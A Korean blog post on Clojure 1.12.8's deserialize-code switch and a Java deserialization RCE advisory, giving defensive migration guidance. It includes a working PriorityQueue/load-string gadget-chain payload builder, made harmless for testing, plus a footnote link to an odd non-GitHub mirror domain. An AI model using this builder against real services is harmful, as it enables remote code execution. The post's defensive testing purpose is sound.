---
title: "Clojure 1.12.8 *deserialize-code*로 코드 역직렬화 제어하기"
description: "Clojure 1.12.8의 *deserialize-code* 기본 거부를 활용해 Java 직렬화가 남은 서비스에서 레거시 위험 경로만 정확히 식별합니다."
date: 2026-12-09 13:33:26 +0900
categories: ["Languages", "Clojure"]
tags: ["clojure", "jvm-serialization", "deserialization", "security", "migration", "java"]
render_with_liquid: false
---

## 기본값이 바뀐 지점만 정확히 짚기

Clojure 1.12.8은 2026-12-02에 배포된 stable release이고, 릴리스 노트에서 Java serialization 스트림을 untrusted로 읽는 행위가 본질적으로 unsafe하다고 다시 못 박습니다.[^1] Clojure Downloads 페이지도 1.12.8이 stable이며 Java 호환성(최소 Java 8, 권장 Java 25)을 명시합니다.[^2]

이번 글에서 중요한 변화는 보안 이슈(GHSA-x4c4-68gp-vrhc) 대응 방식이 1.12.7 → 1.12.8에서 갈아탄 부분입니다.

- 1.12.7은 “Clojure functions will throw on serialization and deserialization by default”로 방향을 잡았고, 필요하면 `-Dclojure.serializable.fns=true`로 opt-in 하게 했습니다.[^3]
- 1.12.8은 그 접근을 대체하면서 **함수 serialization은 항상 허용**으로 되돌리고, 대신 역직렬화 시점의 code execution 위험을 더 정밀하게 제어하는 스위치를 도입했습니다.[^1]

1.12.8이 도입한 것은 두 가지입니다.

- system property `clojure.deserialize.code` (값: true/false/unknown)[^1]
- dynamic var `*deserialize-code*` (system property에서 초기화되며 **default=false**)[^1]

그리고 “function deserialization” 시점에 다음 정책을 적용합니다.

- var가 true면 계속 진행
- var가 false면 `IOException`을 던져 역직렬화를 차단
- var가 `:unknown`이면 `RuntimeException`으로 폭발시켜, 해당 코드 경로가 명시적으로 보호되지 않았음을 개발자에게 알림(진단 목적)[^1]

이 글의 관점은 단순히 차단을 켜는 데서 끝나지 않습니다. Java serialization이 레거시로 남아있는 서비스에서는 (1) 차단이 맞는 경로와 (2) 진단이 필요한 경로를 분리하지 못하면, “다 막아야 한다”와 “어딘가 깨진다” 사이에서 운영이 흔들립니다. `*deserialize-code*`의 `false`와 `:unknown`을 역할 분리해서 쓰면, 실제로 위험한 레거시 경로만 더 빨리 찾을 수 있습니다.

## 공격 체인의 핵심: Clojure function이 Comparator라는 사실

GHSA-x4c4-68gp-vrhc의 요지는 “Java serialization + Clojure의 compiled function object” 조합이 gadget chain으로 이어질 수 있다는 점입니다. advisory는 root cause를 꽤 구체적으로 설명합니다.

- `clojure.lang.AFunction`은 compiled function의 base class이며 `java.util.Comparator`를 구현합니다.[^4]
- `AFunction.compare`는 비교를 위해 `invoke(o1, o2)`를 호출합니다. 즉, compare 자체가 function execution을 트리거합니다.[^4]
- `java.util.PriorityQueue`는 serializable이고, `readObject` 과정에서 heap을 복원하는 과정이 comparator.compare를 호출합니다.[^4]

advisory가 제시하는 한 가지 구성은 다음 아이디어로 요약됩니다.

- comparator로 `clojure.core/apply`
- 큐 원소로 `clojure.core/load-string`과 공격자가 심은 source string

역직렬화 중 compare가 발생하면 `(apply load-string ["<source>"])` 형태로 흘러가며 `load-string`이 compiler eval로 이어져 code execution으로 떨어집니다. advisory는 이 재현이 `*read-eval*`과 무관하다고도 명시합니다.[^4]

여기서 중요한 운영 관점이 하나 나옵니다.

- “우리는 `clojure.core/read-string` 안 쓴다” 같은 얘기는 별 의미가 없습니다.
- 위험의 핵심은 “untrusted Java serialization stream을 읽는 행위” 자체이고, 그 스트림이 function object를 포함할 수 있다는 점입니다. Clojure 1.12.8 릴리스 노트도 같은 방향으로 경고합니다.[^1]

따라서 대응의 출발점은 format을 바꾸거나(권장), 최소한 역직렬화 경로를 식별하고 통제하는 것입니다.

## *deserialize-code*의 세 가지 모드가 의미하는 운영 시나리오

릴리스 노트/changes.md가 설명하는 `*deserialize-code*`의 모드는 단순한 boolean 토글이 아닙니다.[^1]

- `false`는 “막는다”입니다. 역직렬화가 아예 실패해야 맞는 경로(외부 입력, 신뢰 경계 바깥)에서 사용합니다.
- `true`는 “허용한다”입니다. 다만 여기에는 전제가 붙습니다. 그 경로가 정말로 trusted stream인지, 그리고 그 신뢰가 운영/보안 모델에서 설명 가능한지까지 포함해야 합니다.
- `:unknown`은 “진단한다”입니다. 이것은 보안 정책이 아니라 instrumentation에 가깝습니다. 특정 call path가 역직렬화를 보호하고 있는지(즉, 의도적으로 true/false를 선택했는지)를 드러내기 위한 모드입니다.[^1]

예외 타입이 다르게 설계된 것도 의미가 있습니다.

- `false`에서의 `IOException`은 Java serialization call stack 안에서 자연스럽게 흡수/전파되는 축에 가깝습니다(많은 라이브러리가 deserialize 실패를 I/O 실패로 분류).
- `:unknown`에서의 `RuntimeException`은 “설계자가 이 경로를 의도적으로 다루지 않았다”를 강하게 드러내는 쪽입니다. staging에서 터지면 stack trace로 call site를 바로 잡아낼 수 있습니다.

나는 이 구분이 굉장히 실용적이라고 봅니다. “일단 production에서 다 막고, 깨지면 풀자”는 방식은 깨지는 지점이 곧바로 위험 지점인지, 아니면 단지 레거시 통로인지 구분이 잘 안 됩니다. `:unknown`을 staging에서 먼저 돌리면, 깨지는 지점 중에서도 “function deserialization이 실제로 발생하는 지점”만 강하게 수집됩니다.

## JVM serialization이 남아있는 시스템에서 경로를 세 분류로 나누는 기준

레거시 JVM 시스템을 보면 Java serialization이 남아있는 이유는 대체로 비슷합니다.

- 오래된 RPC / 메시징 / 캐시 / 세션 복제 등에서 object graph를 그대로 주고받는 편의성
- “내부망이라 안전하다”는 전제(대부분 시간이 지나며 깨짐)
- 교체 비용(포맷 변경, 프로토콜 버전 관리, 호환성 테스트)

여기서 경로를 세 부류로 잘라야 합니다.

### 1) 차단이 맞는 경로 (block path)

입력이 신뢰 경계를 넘는 경로입니다. 대표적으로는 다음 성질을 가집니다.

- 인터넷/외부 네트워크에서 들어온 payload
- 사용자나 third-party가 쓸 수 있는 저장소에 들어있는 blob(DB row, object storage, cache key 등)
- 멀티테넌트 환경에서 tenant 간 간접 영향이 가능한 채널

이 경로는 원칙적으로 Java serialization 자체를 금지하는 게 맞고, 현실적으로 못 바꾸더라도 최소한 code execution 가능성은 강제로 떨어뜨려야 합니다.

### 2) 허용이 가능한 경로 (allow path)

진짜 내부 trusted stream일 때입니다. 다만 이건 말로만 내부가 아니라 아래 조건이 충족되는 경우를 의미합니다.

- producer가 강하게 인증되고, payload가 변조될 수 없다는 가정이 운영상 성립
- 역직렬화 대상 타입이 좁고(allowlist 가능), 역직렬화 결과가 곧바로 dangerous sink로 이어지지 않음

CERT는 untrusted deserialization을 막고, 필요하면 allowlisting 같은 통제로 제한하라고 권고합니다.[^5] OWASP도 untrusted deserialization이 RCE로 이어질 수 있음을 일반론으로 정리합니다.[^6]

Java serialization을 유지하는 한, 결국 allow path라고 부르는 영역에도 최소한의 구조적 통제가 필요합니다.

### 3) 진단이 필요한 경로 (unknown path)

문제는 대부분 여기에 있습니다.

- 코드상으로는 내부 경로처럼 보이지만, 실제로는 외부가 쓸 수 있는 저장소를 타고 들어옴
- 인프라 변경(메시지 브로커 공유, 캐시 공유, 로그 파이프라인)으로 신뢰 경계가 변했는데 코드가 업데이트되지 않음
- 팀이 바뀌면서 “왜 이걸 직렬화하는지” 문서가 사라짐

이 unknown path를 빨리, 그리고 과탐 없이 찾는 데 `:unknown`이 맞습니다.

## :unknown을 이용해 레거시 위험 경로만 정확히 찾는 절차

여기부터가 실제 적용 절차입니다. 핵심은 “전사적으로 false로 잠그기”가 아니라 “unknown으로 터뜨려서 call path를 채집”한 다음, 그 경로를 allow/block으로 재분류하는 것입니다.

### 1) staging/QA에서 system property를 unknown으로 고정

릴리스 노트에 따르면 system property `clojure.deserialize.code`는 `true/false/unknown`을 값으로 받습니다.[^1]

Clojure CLI 기준으로는 JVM 옵션을 다음처럼 넣는 방식이 일반적입니다.

```bash
clj -J-Dclojure.deserialize.code=unknown -M -m your.main
```

이렇게 하면 `*deserialize-code*`가 기본 `:unknown`으로 초기화되고, 어디선가 function deserialization이 발생했는데 그 경로를 명시적으로 보호하지 않았다면 `RuntimeException`으로 드러납니다.[^1]

### 2) 서비스 내 “역직렬화 진입점”을 한 군데로 모으기

레거시 서비스가 흔히 실패하는 지점이 “ObjectInputStream을 여기저기서 직접 new한다”입니다. 이렇게 흩어져 있으면 나중에 정책을 바꾸기 어렵습니다.

내 경우에는 다음 규칙으로 리팩터링합니다.

- `deserialize`라는 이름의 함수(혹은 Java util 클래스)를 하나 만들고
- 기존 call site는 전부 그 함수만 타게 바꿉니다.

Clojure 코드 예시는 다음 정도가 출발점입니다.

```clojure
(ns legacy.serialization
  (:import (java.io ByteArrayInputStream ObjectInputStream)
           (java.util Base64)))

(defn ^bytes base64->bytes [^String s]
  (.decode (Base64/getDecoder) s))

(defn ^Object java-deserialize-bytes [^bytes bs]
  (with-open [in (ObjectInputStream. (ByteArrayInputStream. bs))]
    (.readObject in)))

(defn ^Object java-deserialize-base64 [^String b64]
  (java-deserialize-bytes (base64->bytes b64)))
```

여기까지는 그냥 정리입니다. 이제 `*deserialize-code*` 정책을 태울 위치가 생깁니다.

### 3) allow/block을 binding으로 명시하고, 나머지는 :unknown에 맡기기

릴리스 노트에서 말하는 dynamic var `*deserialize-code*`는 thread-local binding으로 다루게 설계된 것으로 보는 게 자연스럽습니다(일반적인 dynamic var 패턴).[^1]

문서가 아직 충분히 따라오지 않을 수 있으니, 실제 서비스에서는 먼저 REPL에서 var 해석을 확인하는 쪽이 안전합니다.

```clojure
(resolve '*deserialize-code*)
;; 혹은
(resolve 'clojure.core/*deserialize-code*)
```

그 다음, 래퍼를 이렇게 잡습니다.

```clojure
(ns legacy.serialization.guard
  (:require [legacy.serialization :as ser]))

(defn deserialize-with-mode
  "mode는 true / false / :unknown 중 하나"
  [mode b64]
  (binding [*deserialize-code* mode]
    (ser/java-deserialize-base64 b64)))
```

그리고 call site를 “결정된 곳은 명시적으로” 바꿉니다.

- 외부 요청을 받는 endpoint라면 `mode=false`
- 완전히 내부(예: 같은 프로세스가 쓴 로컬 파일을 다시 읽는 형태)라고 확신할 수 있는 제한된 경로라면 `mode=true`
- 아직 분류가 안 된 곳은 건드리지 않습니다. staging에서는 기본이 :unknown이므로, 그 경로에서 function deserialization이 실제로 발생하면 알아서 터집니다.

이 방식이 좋은 이유는, 서비스에서 Java serialization이 “사용되기만 한다”와 “function deserialization이 실제로 일어난다”는 다른 사건이기 때문입니다. 운영자가 진짜 찾고 싶은 건 후자입니다.

### 4) stack trace를 수집해 ‘레거시 위험 경로’만 티켓으로 만들기

`:unknown`이 터지면 `RuntimeException`이 발생합니다.[^1] 여기서 중요한 건 “무조건 production 장애를 막겠다”가 아니라, “staging에서 stack trace를 확보해서 정확한 call chain을 붙잡겠다”입니다.

내 경우에는 다음 정보를 함께 남깁니다.

- 예외 타입(unknown인지, false인지)
- request id / message id
- 역직렬화 입력의 출처(토픽, DB table, cache namespace)
- payload 크기

payload 내용을 로깅하는 것은 대부분의 경우 위험합니다(민감정보, 2차 공격 재료). 출처 메타데이터만 남겨도 충분합니다.

## 서비스에 실제로 넣는 형태: 정책을 “경로에 귀속”시키기

`*deserialize-code*`는 전역 스위치가 아니라 “이 역직렬화 경로가 어떤 신뢰 모델을 가정하는지”를 표현하는 장치로 쓰는 게 맞습니다.

나는 보통 아래처럼 정책을 data로 둡니다.

```clojure
(ns legacy.serialization.policy)

(defn source->mode [source]
  (case source
    :public-http false
    :partner-s2s false
    :internal-cache true
    :internal-batch true
    ;; 분류 전
    :unknown :unknown))
```

그리고 실제 호출부는 다음처럼 흐르게 합니다.

```clojure
(ns legacy.serialization.entry
  (:require [legacy.serialization.guard :as guard]
            [legacy.serialization.policy :as policy]))

(defn deserialize-message [{:keys [source payload-b64]}]
  (let [mode (policy/source->mode source)]
    (guard/deserialize-with-mode mode payload-b64)))
```

이렇게 해두면 장점이 두 가지입니다.

- 운영에서 경로를 분류할 때 코드 전체를 grep하지 않아도 됩니다.
- `:unknown`이 남아있다는 사실이 곧 “아직 신뢰 경계 정의가 끝나지 않았다”는 신호가 됩니다.

## 재현 가능한 검증 실험: 1.12.6 ↔ 1.12.8에서 무엇이 달라지는지

보안 변경을 서비스에 넣을 때 제일 위험한 순간은 “막연히 안전해졌다고 믿는 순간”입니다. 이번 케이스는 advisory가 꽤 자세한 재현 코드를 제공하므로, 서비스 팀 내부에서도 재현 테스트를 한 번 만들어두는 게 좋습니다.[^4]

여기서는 내가 실제로 만들 법한 최소 구성을 정리합니다.

- payload builder: 공격자 역할(직렬화 blob 생성)
- victim runner: 서비스 역할(역직렬화)
- 비교 축: Clojure 1.12.6 vs 1.12.8, 그리고 `clojure.deserialize.code` 값

### deps.edn

Clojure 1.12.8 좌표는 Downloads 페이지에 나와 있습니다.[^2]

```clojure
{:deps {org.clojure/clojure {:mvn/version "1.12.8"}}}
```

### Victim: 단순 readObject 실행기

```clojure
(ns demo.victim
  (:import (java.io FileInputStream ObjectInputStream)))

(defn -main [& [path]]
  (let [path (or path "payload.ser")]
    (with-open [in (ObjectInputStream. (FileInputStream. path))]
      (println "about to readObject")
      (let [v (.readObject in)]
        (println "readObject ok, class=" (class v))))))
```

여기에 `*deserialize-code*` binding을 추가해서 allow/block/unknown을 강제로 시험할 수도 있습니다.

```clojure
(ns demo.victim
  (:import (java.io FileInputStream ObjectInputStream)))

(defn run [path]
  (with-open [in (ObjectInputStream. (FileInputStream. path))]
    (.readObject in)))

(defn -main [& [path mode]]
  (let [path (or path "payload.ser")
        mode (case mode
               "true" true
               "false" false
               "unknown" :unknown
               nil :unknown)]
    (println "mode=" mode)
    (binding [*deserialize-code* mode]
      (try
        (let [v (run path)]
          (println "OK" (class v)))
        (catch Throwable t
          (println "FAILED" (.getName (class t)) (.getMessage t))
          (throw t))))))
```

릴리스 노트대로라면 false는 `IOException`, unknown은 `RuntimeException` 계열로 관측될 가능성이 큽니다.[^1]

### Builder: advisory 아이디어를 그대로 따라가되, 서비스 테스트에 맞게 정리

advisory는 `PriorityQueue` + comparator.apply + element.load-string 구성을 설명하고, 특정 OS 커맨드를 실행하는 예시까지 제공합니다.[^4]

서비스 팀 내부 테스트에서는 다음 원칙을 씁니다.

- 절대 운영 서버에서 실행하지 않는다.
- 네트워크 콜을 하지 않는다.
- side effect는 로컬 temp 파일 생성 정도로 제한한다.

builder는 Java로 작성하는 편이 낫습니다. 실제 공격 벡터가 Java serialization이기 때문에, “Clojure로 만들었으니 안전” 같은 착시를 줄이기 좋습니다.

여기서는 advisory의 구조를 참고해 내가 새로 작성할 만한 스켈레톤만 제시합니다(핵심은 comparator가 Clojure function object가 되도록 만드는 것). 세부는 advisory 내용을 직접 확인하고 팀 정책에 맞게 조정하는 게 안전합니다.[^4]

```java
// BuildPayload.java (테스트 전용)
// 컴파일: javac -cp "$(clojure -Spath)" BuildPayload.java
// 실행:    java --add-opens java.base/java.util=ALL-UNNAMED -cp "$(clojure -Spath):." BuildPayload

import clojure.java.api.Clojure;
import clojure.lang.IDeref;
import clojure.lang.PersistentVector;

import java.io.FileOutputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.util.Comparator;
import java.util.PriorityQueue;

public class BuildPayload {
  static Object cljFn(String ns, String name) {
    return ((IDeref) Clojure.var(ns, name)).deref();
  }

  static void set(Object target, String field, Object value) throws Exception {
    Field f = target.getClass().getDeclaredField(field);
    f.setAccessible(true);
    f.set(target, value);
  }

  public static void main(String[] args) throws Exception {
    // 실행되는 코드는 팀 환경에서 무해한 형태로 제한
    String code = "(do (spit \"./proof.txt\" \"executed\") 0)";

    Object apply = cljFn("clojure.core", "apply");
    Object loadString = cljFn("clojure.core", "load-string");

    PersistentVector arg = PersistentVector.create(new Object[]{code});

    PriorityQueue<Object> pq = new PriorityQueue<>(2, (Comparator<Object>) apply);

    // PriorityQueue는 add 과정에서 compare가 일어나므로, backing array를 reflection으로 심는다.
    set(pq, "queue", new Object[]{loadString, arg});
    set(pq, "size", 2);

    try (ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("payload.ser"))) {
      oos.writeObject(pq);
    }

    System.out.println("payload.ser written");
  }
}
```

advisory도 builder 쪽에서 reflection을 쓰려면 `--add-opens`가 필요하다고 설명합니다.[^4] victim(서비스 역할)은 오히려 “아무 옵션 없이” `ObjectInputStream.readObject`만 호출하는 게 포인트입니다.

### 관측 포인트

- 1.12.6에서는 advisory가 말하는 방식으로 code execution이 가능하다고 보고합니다(여러 버전에서 재현).[^4]
- 1.12.8에서는 default가 false라면 function deserialization이 차단되어야 합니다.[^1]
- staging에서는 `-Dclojure.deserialize.code=unknown`을 주고, victim 코드에 explicit binding을 넣지 않은 상태로 돌려보면, “어떤 경로에서 보호 없이 function deserialization이 발생했는지”를 더 공격적으로 드러낼 수 있습니다.[^1]

이 실험은 단순 재현을 넘어서, 서비스에 `*deserialize-code*`를 적용한 뒤 실제로 정책이 기대대로 먹는지 확인하는 회귀 테스트로도 쓸 수 있습니다.

## 함정과 트레이드오프

### 1) 이건 Java serialization을 안전하게 만들어주는 기능이 아니다

Clojure 릴리스 노트는 “untrusted serialized Java data를 읽는 것은 inherently unsafe”라고 명확히 말합니다.[^1] OWASP/CERT도 같은 결론을 다른 각도에서 반복합니다.[^6]

`*deserialize-code*`는 Clojure function deserialization에서의 code execution을 겨냥한 제어입니다. 그 외의 gadget chain, third-party classpath gadget, 혹은 application-specific `readObject` 구현 위험을 없애주지는 않습니다.

운영에서 흔히 벌어지는 착각은 “이 스위치가 있으니 Java serialization을 계속 써도 된다”입니다. 그 결론은 대체로 틀립니다.

### 2) :unknown은 production 기본값으로 두기 어렵다

`:unknown`은 진단을 위해 일부러 runtime 성격의 예외를 던지는 모드입니다.[^1]

- staging에서는 유용합니다.
- production에서 기본값이 :unknown이면, 어느 날 특정 payload에서 function이 섞여 들어오는 순간 장애 양상이 더 거칠어질 수 있습니다.

내 결론은 다음입니다.

- production 기본은 false(차단)
- allow가 필요한 경로만 코드로 좁혀서 true
- :unknown은 staging/QA에서 기간을 정해 사용

### 3) thread 경계를 넘는 코드에서는 binding 전파를 의식해야 한다

dynamic var은 thread-local입니다. 따라서 다음 같은 상황에서 “나는 binding했다고 생각했는데 실제론 안 됐다”가 나오기 쉽습니다.

- executor/thread pool에 작업을 넘기는 경우
- async 파이프라인(core.async, future, scheduler)에서 deserialize가 다른 스레드에서 일어나는 경우

이 문제는 `*deserialize-code*`만의 문제가 아니고, `*warn-on-reflection*` 같은 모든 dynamic var이 동일하게 겪는 문제입니다. 정책 적용을 deserialize 함수 내부(가장 안쪽)로 밀어넣는 이유가 여기 있습니다.

### 4) 함수 serialization이 허용된다는 것은 “어딘가에 payload가 저장될 수 있다”는 뜻이기도 하다

1.12.8은 “Function serialization is always allowed”로 바뀌었습니다.[^1]

여기서 서비스 관점의 리스크는 다음입니다.

- 우리 서비스가 function을 serialize해서 어딘가(캐시, 파일, 메시지)에 남기면
- 나중에 그 blob이 다른 경로(혹은 다른 서비스)에서 deserialize될 가능성이 생깁니다.

즉, inbound 차단만으로 끝내면 “우리 outbound가 다른 시스템의 inbound 취약점이 된다” 같은 형태가 남을 수 있습니다. 레거시 환경에서는 흔한 사고 패턴입니다.

나는 그래서 “왜 function이 serialize되는가”를 같이 추적합니다. 대부분은 의도하지 않은 저장(세션, 캐시, 작업 큐)에서 발생합니다.

## 도입 판단 기준

정리하면, Clojure 1.12.8의 `clojure.deserialize.code` / `*deserialize-code*`는 보안 관점에서 두 가지 가치를 제공합니다.

1) default가 false이므로, function deserialization이 “그냥 되던 시대”가 끝납니다.[^1]
2) `:unknown`이라는 진단 모드를 통해 레거시 시스템에서 “정말 위험한 경로”를 빠르게 뽑아낼 수 있습니다.[^1]

도입 의사결정은 다음 질문으로 수렴합니다.

- 우리 시스템에 Java serialization이 남아있는가
- 그 스트림이 trust boundary를 넘는가(넘는다면, 즉시 차단/교체가 목표)
- 내부 경로라고 주장하는 곳은 정말로 내부인가(운영/권한/변조 가능성까지 포함)
- function object가 직렬화되어 저장되는 경로가 있는가(있다면 저장을 끊는 게 먼저)

내 결론은 “막는 것”보다 “정확히 찾는 것”이 우선일 때가 많다는 쪽입니다. 1.12.8의 기본 거부와 `:unknown` 진단 모드는, Java serialization이 남아있는 조직에서 레거시 위험 경로만 분리해서 제거하는 데 현실적인 발판이 됩니다.

## 참고 자료

- [Clojure 1.12.8 발표](https://clojure.org/news/2026/12/02/clojure-1-12-8)
- [Clojure Downloads: 1.12.8 좌표와 Java 호환성](https://clojure.org/releases/downloads)
- [Clojure Dev Changelog: 1.12.7/1.12.8 보안 항목](https://clojure.org/releases/devchangelog)
- [Clojure changes.md: 1.12.7/1.12.8 보안 노트](https://github.com/clojure/clojure/blob/master/changes.md)
- [GHSA-x4c4-68gp-vrhc: Deserialization of Untrusted Data Allows Remote Code Execution](https://github.com/clojure/clojure/security/advisories/GHSA-x4c4-68gp-vrhc)
- [OWASP Deserialization Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html)
- [SEI CERT Oracle Coding Standard: SER12-J](https://cmu-sei.github.io/secure-coding-standards/sei-cert-oracle-coding-standard-for-java/rules/serialization-ser/ser12-j/)

[^1]: <https://clojure.org/news/2026/12/02/clojure-1-12-8>
[^2]: <https://clojure.org/releases/downloads>
[^3]: <https://cf-gh.majcj4896.dpdns.org/clojure/clojure/blob/master/changes.md>
[^4]: <https://github.com/clojure/clojure/security/advisories/GHSA-x4c4-68gp-vrhc>
[^5]: <https://cmu-sei.github.io/secure-coding-standards/sei-cert-oracle-coding-standard-for-java/rules/serialization-ser/ser12-j/>
[^6]: <https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html>

<!-- Google tag (gtag.js) -->
<script async src="https://www.googletagmanager.com/gtag/js?id=G-7990TVG7C7"></script>
<script>
  window.dataLayer = window.dataLayer || [];
  function gtag(){dataLayer.push(arguments);}
  gtag('js', new Date());

  gtag('config', 'G-7990TVG7C7');
</script>
